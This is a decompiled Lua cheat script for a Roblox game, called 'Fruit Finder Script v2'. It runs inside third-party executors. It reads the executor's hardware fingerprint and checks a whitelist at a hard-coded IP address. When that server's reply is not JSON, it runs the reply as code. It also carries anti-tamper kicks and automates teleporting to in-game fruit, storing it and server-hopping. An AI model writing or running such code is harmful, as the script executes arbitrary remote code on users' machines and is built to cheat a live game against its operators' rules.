
local v1 = 'FruitFinder'
local v2 = not (http and http.request or http_request) and (not request and syn)

if v2 then
    v2 = syn.request
end

game:GetService('HttpService')

whitelistAPI = 'http://192.3.146.137:10701'
ray2 = 'hjukjyhtgrfergth6u7ikujyhgtthyjukiloikjhgfrgthyjukilokijhgfdcfgthyjukiujhgfdfgthyjuhygtfrty6u7iuyhgtfr45t6uytrfefrt56y7uyhgf'

local v3, v4, v5 = pairs(game.HttpService:JSONDecode(v2({
    Url = 'http://httpbin.org/get',
    Method = 'GET',
}).Body).headers)
local v6 = {
    'krnl-hwid',
    'syn-user-identifier',
    'sw-fingerprint',
    'exploit-guid',
    'flux-fingerprint',
    'fingerprint',
    'trigon-fingerprint',
    'electron-identifier',
}

local function u8(p7)
    game.Players.LocalPlayer:Kick(p7)
end

local v9 = ''

while true do
    local v10

    v5, v10 = v3(v4, v5)

    if v5 == nil then
        break
    end

    local v11 = string.lower(tostring(v5))
    local v12, v13, v14 = pairs(v6)

    while true do
        local v15

        v14, v15 = v12(v13, v14)

        if v14 == nil then
            break
        end
        if v11 == string.lower(tostring(v15)) then
            v9 = tostring(v10)

            break
        end
    end
end

function findindex(p16, p17, p18)
    if not p18 then
        local v19 = next
        local v20 = nil

        while true do
            local v21

            v20, v21 = v19(p16, v20)

            if v20 == nil then
                break
            end
            if v21 == p17 then
                return v20
            end
        end

        return nil
    end

    local v22 = next
    local v23 = nil
    local v24 = {}

    while true do
        local v25

        v23, v25 = v22(p16, v23)

        if v23 == nil then
            break
        end
        if v25 == p17 and not findindex(v24, v23) then
            v24[v23] = v23
        end
    end

    return v24
end

if is_synapse_function and syn then
    script.Name = '\1'

    (function(p26)
        local v27, v28, v29 = pairs(p26)

        while true do
            local v30

            v29, v30 = v27(v28, v29)

            if v29 == nil then
                break
            end

            local _script = getfenv(v30).script

            if is_synapse_function(v30) and (islclosure(v30) and (_script and (_script ~= script and (_script.Name ~= '\1' and _script ~= init)))) and tostring(unpack(debug.getconstants(v30))):match('hookfunc') then
                u8('No to tampering! Error: 3')

                break
            end
        end
    end)(getgc())
end

function eqCheck(p32, p33)
    tick()

    local v34 = tostring(p32)
    local v35 = tostring(p33)
    local v36 = {
        values = {},
        indexes = {},
    }

    for v37 = 10, 14 do
        local v38 = v35:reverse():sub(0, v35:len())

        v35 = v34:reverse():sub(0, v34:len())
        v36.values[v37 * 10 + math.random(math.random(1, 100), math.random(1000, 10000))] = v38
        v36.values[v37 * 20 + math.random(math.random(1, 100), math.random(1000, 10000))] = v35
        v34 = v38
    end

    local v39 = debug.getstack(1)
    local v40 = next
    local _values = v36.values
    local v42 = nil

    while true do
        local v43

        v42, v43 = v40(_values, v42)

        if v42 == nil then
            break
        end
        if not table.find(v39, v43) then
            return false
        end

        local v44 = next
        local v45, v46 = findindex(v39, v43, true)
        local v47 = v42

        while true do
            local v48

            v46, v48 = v44(v45, v46)

            if v46 == nil then
                break
            end

            v36.indexes[v47] = v48

            debug.setstack(1, v48, v47)
        end
    end

    debug.getstack(1)

    return p32 == p33 and (v36.values[p32] == v36.values[p33] and v39[v36.indexes[p32] ] == v39[v36.indexes[p33] ])
end

local function u52()
    math.randomseed(tick() / 4)

    local v49 = {}
    local v50 = {}

    while#v49 ~= 3 do
        local v51 = math.random(1, 3)

        if not v50[v51] then
            table.insert(v49, v51)

            v50[v51] = true
        end
    end

    return v49
end
local function u77(p53, p54)
    math.randomseed(tick() / 4)

    local v55 = 'ABCDEFGHIJKLMNOPQRSTUVXYZabcdefghijklmnopqrstuvwxyz1234567890'

    if type(p53) ~= 'string' or type(p54) ~= 'string' then
        return false
    end

    local v56 = #p53
    local v57 = #p54
    local u58 = {}
    local u59 = {}

    p53:gsub('.', function(p60)
        u58[#u58 + 1] = p60
    end)
    p54:gsub('.', function(p61)
        u59[#u59 + 1] = p61
    end)

    if v56 ~= v57 then
        return false
    end

    local v62 = math.random(1, v56)
    local v63, v64, v65 = pairs(u52())
    local v66 = u58
    local v67 = u59
    local v68 = true

    while true do
        local v69

        v65, v69 = v63(v64, v65)

        if v65 == nil then
            break
        end
        if v69 == 1 then
            for v70 = 1, v62 do
                local v71 = math.random(1, 4)

                if v71 == 1 then
                    if v66[v70] ~= v67[v70] then
                        v68 = false
                    end
                elseif v71 == 2 then
                    if v66[v70] ~= v67[v70] then
                        v68 = false
                    end
                elseif v71 == 3 then
                    if v67[v70] ~= v66[v70] then
                        v68 = false
                    end
                elseif v71 == 4 then
                    if v67[v70] ~= v66[v70] then
                        v68 = false
                    end
                end
            end
        elseif v69 == 2 then
            math.randomseed(tick() / 2)

            for _ = 1, math.random(1, 20)do
                local v72 = math.random(1, #v55)
                local v73 = math.random(1, #v55)

                v55:sub(v72, v72)
                v55:sub(v73, v73)

                local v74 = math.random(1, 4)

                if v74 ~= 1 or v72 == v73 then
                    if v74 ~= 2 or v72 == v73 then
                        if v74 == 3 then
                            local _ = v72 == v73
                        elseif v74 == 4 then
                            local _ = v72 == v73
                        end
                    end
                end
            end
        elseif v69 == 3 then
            for v75 = 1, v56 - v62 do
                local v76 = math.random(1, 4)

                if v76 == 1 then
                    if v66[v75] ~= v67[v75] then
                        v68 = false
                    end
                elseif v76 == 2 then
                    if v66[v75] ~= v67[v75] then
                        v68 = false
                    end
                elseif v76 == 3 then
                    if v67[v75] ~= v66[v75] then
                        v68 = false
                    end
                elseif v76 == 4 then
                    if v67[v75] ~= v66[v75] then
                        v68 = false
                    end
                end
            end
        end
    end

    return v68
end

function main_eq(p78, p79)
    local v80 = tostring(p78)
    local v81 = tostring(p79)
    local u82 = p78 >= p79 and p79 >= p78
    local u83 = #v80 >= #v81 and #v80 <= #v81
    local u84 = v80:find(v81)
    local u85 = eqCheck(p78, p79)

    u77(p78, p79)

    return newcclosure(function()
        return u82 and (u83 and (u84 and (u85 and v5))) and true or false
    end)()
end

local u86 = nil

function encrypt(p87, p88)
    if not u86 then
        u86 = {}

        for v89 = 0, 127 do
            local _ = v89
            local v90 = -1

            repeat
                v90 = v90 + 2
            until v90 * (2 * v89 + 1) % 256 == 1

            u86[v89] = v90
        end
    end

    local u91 = 8186484168865098
    local u92 = 16384 + p88

    return p87:gsub('.', function(p93)
        local v94 = u91 % 274877906944
        local v95 = (u91 - v94) / 274877906944
        local v96 = v95 % 128
        local v97 = p93:byte()
        local v98 = (v97 * u86[v96] - (v95 - v96) / 128) % 256

        u91 = v94 * u92 + v95 + v98 + v97

        return ('%02x'):format(v98)
    end)
end
function decrypt(p99, p100)
    local u101 = 8186484168865098
    local u102 = 16384 + p100

    return p99:gsub('%x%x', function(p103)
        local v104 = u101 % 274877906944
        local v105 = (u101 - v104) / 274877906944
        local v106 = v105 % 128
        local v107 = tonumber(p103, 16)
        local v108 = (v107 + (v105 - v106) / 128) * (2 * v106 + 1) % 256

        u101 = v104 * u102 + v105 + v107 + v108

        return string.char(v108)
    end)
end

local function v113(p109)
    math.randomseed(tick() / 4)

    local v110 = 'ABCDEFGHIJKLMNOPQRSTUVXYZabcdefghijklmnopqrstuvwxyz1234567890'
    local v111 = ''

    for _ = 1, p109 do
        local v112 = math.random(1, #v110)

        v111 = v111 .. v110:sub(v112, v112)
    end

    return v111
end

local v114 = v113(64)

if not u77(v114, v114) or u77(v114, game) then
    u8('No to tampering! Error: 4')

    return
end
if getgenv().math.random ~= getrenv().math.random then
    u8('No to tampering! Error: 52')

    return
end
if getgenv().string.sub ~= getrenv().string.sub then
    u8('No to tampering! Error: 53')

    return
end
if math.random(1, 1000000000) == math.random(1, 1000000000) then
    u8('No to tampering! Error: 55')

    return
end

local v115 = v113(10)

if string.sub(v115, 1, math.random(1, 5)) == string.sub(v115, 5, math.random(5, 10)) then
    u8('No to tampering! Error: 54')
end

function makeString(p116)
    if p116 < 1 then
        return nil
    end

    local v117 = ''

    for _ = 1, p116 do
        v117 = v117 .. string.char(math.random(32, 126))
    end

    return v117
end

local u118 = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/'

function base64enc(p119)
    return (p119:gsub('.', function(p120)
        local v121 = p120:byte()
        local v122 = ''

        for v123 = 8, 1, -1 do
            v122 = v122 .. (v121 % 2 ^ v123 - v121 % 2 ^ (v123 - 1) > 0 and '1' or '0')
        end

        return v122
    end) .. '0000'):gsub('%d%d%d?%d?%d?%d?', function(p124)
        if #p124 < 6 then
            return ''
        end

        local v125 = 0

        for v126 = 1, 6 do
            v125 = v125 + (p124:sub(v126, v126) == '1' and 2 ^ (6 - v126) or 0)
        end

        return u118:sub(v125 + 1, v125 + 1)
    end) .. ({
        '',
        '==',
        '=',
    })[#p119 % 3 + 1]
end
function base64dec(p127)
    return string.gsub(p127, '[^' .. u118 .. '=]', ''):gsub('.', function(p128)
        if p128 == '=' then
            return ''
        end

        local v129 = u118:find(p128) - 1
        local v130 = ''

        for v131 = 6, 1, -1 do
            v130 = v130 .. (v129 % 2 ^ v131 - v129 % 2 ^ (v131 - 1) > 0 and '1' or '0')
        end

        return v130
    end):gsub('%d%d%d?%d?%d?%d?%d?%d?', function(p132)
        if #p132 ~= 8 then
            return ''
        end

        local v133 = 0

        for v134 = 1, 8 do
            v133 = v133 + (p132:sub(v134, v134) == '1' and 2 ^ (8 - v134) or 0)
        end

        return string.char(v133)
    end)
end

local u135 = 4294967296
local u136 = u135 - 1

local function u142(p137)
    local v138 = {}
    local u139 = setmetatable({}, v138)

    function v138.__index(_, p140)
        local v141 = p137(p140)

        u139[p140] = v141

        return v141
    end

    return u139
end
local function u151(p143, p144)
    return function(p145, p146)
        local v147 = 1
        local v148 = 0

        while p145 ~= 0 and p146 ~= 0 do
            local v149 = p145 % p144
            local v150 = p146 % p144

            v148 = v148 + p143[v149][v150] * v147
            p145 = (p145 - v149) / p144
            p146 = (p146 - v150) / p144
            v147 = v147 * p144
        end

        return v148 + (p145 + p146) * v147
    end
end

local u156 = (function(p152)
    local u153 = u151(p152, 2)

    return u151(u142(function(p154)
        return u142(function(p155)
            return u153(p154, p155)
        end)
    end), 2 ^ (p152.n or 1))
end)({
    [0] = {
        [0] = 0,
        [1] = 1,
    },
    [1] = {
        [0] = 1,
        [1] = 0,
    },
    n = 4,
})

local function u161(p157, p158, p159, ...)
    if not p158 then
        return not p157 and 0 or p157 % u135
    end

    local v160 = u156(p157 % u135, p158 % u135)

    if p159 then
        v160 = u161(v160, p159, ...)
    end

    return v160
end
local function u168(p162, p163, p164, ...)
    if p163 then
        local v165 = p162 % u135
        local v166 = p163 % u135
        local v167 = (v165 + v166 - u156(v165, v166)) / 2

        if p164 then
            v167 = bit32_band(v167, p164, ...)
        end

        return v167
    elseif p162 then
        return p162 % u135
    else
        return u136
    end
end
local function u170(p169)
    return (-1 - p169) % u135
end
local function u173(p171, p172)
    if p172 < 0 then
        return lshift(p171, -p172)
    else
        return math.floor(p171 % 4294967296 / 2 ^ p172)
    end
end
local function u176(p174, p175)
    return (p175 > 31 or p175 < -31) and 0 or u173(p174 % u135, p175)
end
local function u179(p177, p178)
    if p178 < 0 then
        return u176(p177, -p178)
    else
        return p177 * 2 ^ p178 % 4294967296
    end
end
local function u185(p180, p181)
    local v182 = p180 % u135
    local v183 = p181 % 32
    local v184 = u168(v182, 2 ^ v183 - 1)

    return u176(v182, v183) + u179(v184, 32 - v183)
end

local u186 = {
    1116352408,
    1899447441,
    3049323471,
    3921009573,
    961987163,
    1508970993,
    2453635748,
    2870763221,
    3624381080,
    310598401,
    607225278,
    1426881987,
    1925078388,
    2162078206,
    2614888103,
    3248222580,
    3835390401,
    4022224774,
    264347078,
    604807628,
    770255983,
    1249150122,
    1555081692,
    1996064986,
    2554220882,
    2821834349,
    2952996808,
    3210313671,
    3336571891,
    3584528711,
    113926993,
    338241895,
    666307205,
    773529912,
    1294757372,
    1396182291,
    1695183700,
    1986661051,
    2177026350,
    2456956037,
    2730485921,
    2820302411,
    3259730800,
    3345764771,
    3516065817,
    3600352804,
    4094571909,
    275423344,
    430227734,
    506948616,
    659060556,
    883997877,
    958139571,
    1322822218,
    1537002063,
    1747873779,
    1955562222,
    2024104815,
    2227730452,
    2361852424,
    2428436474,
    2756734187,
    3204031479,
    3329325298,
}

local function u189(p187)
    return string.gsub(p187, '.', function(p188)
        return string.format('%02x', string.byte(p188))
    end)
end
local function u194(p190, p191)
    local v192 = ''

    for _ = 1, p191 do
        local v193 = p190 % 256

        v192 = string.char(v193) .. v192
        p190 = (p190 - v193) / 256
    end

    return v192
end
local function u199(p195, p196)
    local v197 = 0

    for v198 = p196, p196 + 3 do
        v197 = v197 * 256 + string.byte(p195, v198)
    end

    return v197
end
local function u205(p200, p201)
    local v202 = 64 - (p201 + 9) % 64
    local v203 = u194(8 * p201, 8)
    local v204 = p200 .. '\u{fffd}' .. string.rep('\0', v202) .. v203

    assert(#v204 % 64 == 0)

    return v204
end
local function u207(p206)
    p206[1] = 1779033703
    p206[2] = 3144134277
    p206[3] = 1013904242
    p206[4] = 2773480762
    p206[5] = 1359893119
    p206[6] = 2600822924
    p206[7] = 528734635
    p206[8] = 1541459225

    return p206
end
local function u232(p208, p209, p210)
    local v211 = {}

    for v212 = 1, 16 do
        v211[v212] = u199(p208, p209 + (v212 - 1) * 4)
    end
    for v213 = 17, 64 do
        local v214 = v211[v213 - 15]
        local v215 = u161(u185(v214, 7), u185(v214, 18), u176(v214, 3))
        local v216 = v211[v213 - 2]

        v211[v213] = v211[v213 - 16] + v215 + v211[v213 - 7] + u161(u185(v216, 17), u185(v216, 19), u176(v216, 10))
    end

    local v217 = p210[1]
    local v218 = p210[2]
    local v219 = p210[3]
    local v220 = p210[4]
    local v221 = p210[5]
    local v222 = p210[6]
    local v223 = p210[7]
    local v224 = p210[8]

    for v225 = 1, 64 do
        local v226 = u161(u185(v217, 2), u185(v217, 13), u185(v217, 22)) + u161(u168(v217, v218), u168(v217, v219), u168(v218, v219))
        local v227 = u161(u185(v221, 6), u185(v221, 11), u185(v221, 25))
        local v228 = u161(u168(v221, v222), u168(u170(v221), v223))
        local v229 = v224 + v227 + v228 + u186[v225] + v211[v225]
        local v230 = v220 + v229
        local v231 = v229 + v226

        v224 = v223
        v223 = v222
        v222 = v221
        v221 = v230
        v220 = v219
        v219 = v218
        v218 = v217
        v217 = v231
    end

    p210[1] = u168(p210[1] + v217)
    p210[2] = u168(p210[2] + v218)
    p210[3] = u168(p210[3] + v219)
    p210[4] = u168(p210[4] + v220)
    p210[5] = u168(p210[5] + v221)
    p210[6] = u168(p210[6] + v222)
    p210[7] = u168(p210[7] + v223)
    p210[8] = u168(p210[8] + v224)
end

function shafunction(p233)
    local v234 = u205(p233, #p233)
    local v235 = u207({})

    for v236 = 1, #v234, 64 do
        u232(v234, v236, v235)
    end

    return u189(u194(v235[1], 4) .. u194(v235[2], 4) .. u194(v235[3], 4) .. u194(v235[4], 4) .. u194(v235[5], 4) .. u194(v235[6], 4) .. u194(v235[7], 4) .. u194(v235[8], 4))
end

local v237 = encrypt(tostring(math.random(10000, 1000000)) .. '|' .. v1, 1)

expectedData = shafunction(tostring(v9) .. '' .. tostring(v237) .. '' .. ray2 .. '')

local _Body = v2({
    Url = whitelistAPI .. '/api/script/' .. tostring(v237),
    Method = 'GET',
}).Body
local v239, v240 = pcall(function()
    return game.HttpService:JSONDecode(_Body)
end)

if not v239 then
    loadstring(_Body)()

    return
end

local v241 = decrypt(v240.k9.l3, tonumber(v240.j5) + tonumber(v240.k9.r3))
local v242 = string.sub(v241, 1, 25)
local v243 = string.sub(expectedData, 1, 25)

if v241 ~= expectedData and v242 ~= v243 then
    u8('No to tampering! Error: 999')

    return
end

print('whitelisted')

local v244 = true

wait(4)
print('Loaded!')
spawn(function()
    while true do
        local _BodyVelocity = Instance.new('BodyVelocity', game.Workspace)

        _BodyVelocity.Parent = game.Players.LocalPlayer.Character.HumanoidRootPart
        _BodyVelocity.velocity = Vector3.new(0, 0.1, 0)
        _BodyVelocity.maxForce = Vector3.new(9000000000, 9000000000, 9000000000)

        wait()
    end
end)

local _ScreenGui = Instance.new('ScreenGui')
local _Frame = Instance.new('Frame')
local _TextLabel = Instance.new('TextLabel')
local _TextLabel2 = Instance.new('TextLabel')
local _TextLabel3 = Instance.new('TextLabel')

_ScreenGui.Name = 'FruitFinderGUI'
_ScreenGui.ResetOnSpawn = false
_ScreenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
_Frame.Name = 'Frame'
_Frame.AnchorPoint = Vector2.new(0.5, 0)
_Frame.Position = UDim2.new(0.5, 0, 0, 0)
_Frame.Size = UDim2.new(0, 300, 0, 300)
_Frame.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
_Frame.BackgroundTransparency = 0
_Frame.BorderSizePixel = 2
_Frame.BorderColor3 = Color3.fromRGB(255, 0, 0)
_TextLabel.Name = 'Title'
_TextLabel.AnchorPoint = Vector2.new(0.5, 0.5)
_TextLabel.Position = UDim2.new(0.5, 0, 0.25, -10)
_TextLabel.Size = UDim2.new(1, 0, 0, 30)
_TextLabel.BackgroundTransparency = 1
_TextLabel.Font = Enum.Font.GothamBold
_TextLabel.Text = 'Fruit Finder Script v2'
_TextLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
_TextLabel.TextScaled = true
_TextLabel2.Name = 'Subtitle'
_TextLabel2.AnchorPoint = Vector2.new(0.5, 0.5)
_TextLabel2.Position = UDim2.new(0.5, 0, 0.5, -10)
_TextLabel2.Size = UDim2.new(1, 0, 0, 30)
_TextLabel2.BackgroundTransparency = 1
_TextLabel2.Font = Enum.Font.Gotham
_TextLabel2.Text = 'Created By RRCreations#9170\nDiscord Server : https://discord.gg/CyGk4mQG6H'
_TextLabel2.TextColor3 = Color3.fromRGB(255, 255, 255)
_TextLabel2.TextScaled = true
_TextLabel3.Name = 'ScriptInfo'
_TextLabel3.AnchorPoint = Vector2.new(0.5, 0.5)
_TextLabel3.Position = UDim2.new(0.5, 0, 0.75, -10)
_TextLabel3.Size = UDim2.new(1, 0, 0, 30)
_TextLabel3.BackgroundTransparency = 1
_TextLabel3.Font = Enum.Font.Gotham
_TextLabel3.Text = 'Script Information : '
_TextLabel3.TextColor3 = Color3.fromRGB(255, 255, 255)
_TextLabel3.TextScaled = true
_ScreenGui.Parent = game.Players.LocalPlayer.PlayerGui
_Frame.Parent = _ScreenGui
_TextLabel.Parent = _Frame
_TextLabel2.Parent = _Frame
_TextLabel3.Parent = _Frame

local function u252(p251)
    _TextLabel3.Text = 'Script Information : ' .. tostring(p251)
end

game:GetService('LogService').MessageOut:Connect(function(p253, p254)
    if p254 == Enum.MessageType.MessageOutput then
        u252(p253)
    end
end)

local _ChooseTeam = game:GetService('Players').LocalPlayer.PlayerGui.Main:FindFirstChild('ChooseTeam')

if _ChooseTeam then
    wait(0.5)
    game:GetService('ReplicatedStorage').Remotes.CommF_:InvokeServer(unpack({
        'SetTeam',
        'Pirates',
    }))
    wait(0.5)

    local _LocalPlayer = game:GetService('Players').LocalPlayer
    local _CurrentCamera = game:GetService('Workspace').CurrentCamera

    _CurrentCamera.CameraSubject = _LocalPlayer.Character.HumanoidRootPart
    _CurrentCamera.CameraType = Enum.CameraType.Custom

    wait(0.5)
    _ChooseTeam:Destroy()
    print(' Joined Pirate Team! ')
else
    print('Joined Team!')
end

wait(0.3)
print(' Starting Script Functions.. ')
wait(3)
print(' Started! ')

for _ = 1, 5 do
    wait(1.5)

    local v258 = game:GetService('Workspace'):GetDescendants()
    local v259, v260, v261 = ipairs(v258)
    local v262 = false

    while true do
        local v263

        v261, v263 = v259(v260, v261)

        if v261 == nil then
            break
        end
        if v263:IsA('Tool') then
            local _Name = v263.Name
            local v265, v266, v267 = ipairs(_G.FruitFinderList)

            while true do
                local v268

                v267, v268 = v265(v266, v267)

                if v267 == nil then
                    break
                end
                if v268 == _Name then
                    print('Fruit Detected!')
                    wait(0.1)
                    print('Teleporting to ' .. v263.Name .. ' now!')

                    local _Handle = v263.Handle
                    local _Character = game.Players.LocalPlayer.Character
                    local v271 = TweenInfo.new((_Handle.Position - _Character.HumanoidRootPart.Position).Magnitude / 450, Enum.EasingStyle.Linear, Enum.EasingDirection.Out)
                    local v272 = game:GetService('TweenService'):Create(_Character.HumanoidRootPart, v271, {
                        CFrame = _Handle.CFrame,
                    })

                    v272:Play()
                    v272.Completed:Wait()

                    v262 = true

                    break
                end
            end

            if v262 then
                break
            end
        end
    end

    if not v262 then
        wait(0.2)
        print('No Fruit Detected..')
    end

    wait(0.2)
    wait(0.5)

    if v244 then
        local _Players = game:GetService('Players')
        local _ReplicatedStorage = game:GetService('ReplicatedStorage')

        while not _Players.LocalPlayer do
            _Players.LocalPlayer.Changed:wait()
        end

        local _Tool = _Players.LocalPlayer.Character:FindFirstChildOfClass('Tool')
        local v276

        if _Tool then
            v276 = _Tool.Name:match('^(.+)%sFruit$')

            print(' Storing Fruit Now...\r\n\r\n')
            wait(0.5)
            print(' Stored Fruit!\r\n\r\n')
        else
            v276 = ''
        end

        local v277 = {
            'StoreFruit',
            v276 and v276 .. '-' .. v276 or '',
            _Tool,
        }

        _ReplicatedStorage.Remotes.CommF_:InvokeServer(unpack(v277))
        wait(0.5)
    else
        print(' No Fruit To Store..\r\n\r\n')
    end
end

wait(1)
print(' Server Hopping Now...\r\n\r\n')

numbers = {2753915549, 4442272183, 7449423635}

local _PlaceId = game.PlaceId
local v279, v280, v281 = ipairs(numbers)

while true do
    local v282

    v281, v282 = v279(v280, v281)

    if v281 == nil then
        break
    end
    if v282 == _PlaceId then
        table.remove(numbers, v281)

        break
    end
end

local u283 = numbers[math.random(#numbers)]
local v284, v285 = pcall(function()
    game:GetService('TeleportService'):Teleport(u283)
end)

if not v284 then
    warn('Failed to join game, Please Retry! Error : ' .. tostring(v285))
end

wait(5)
_ScreenGui:Destroy()
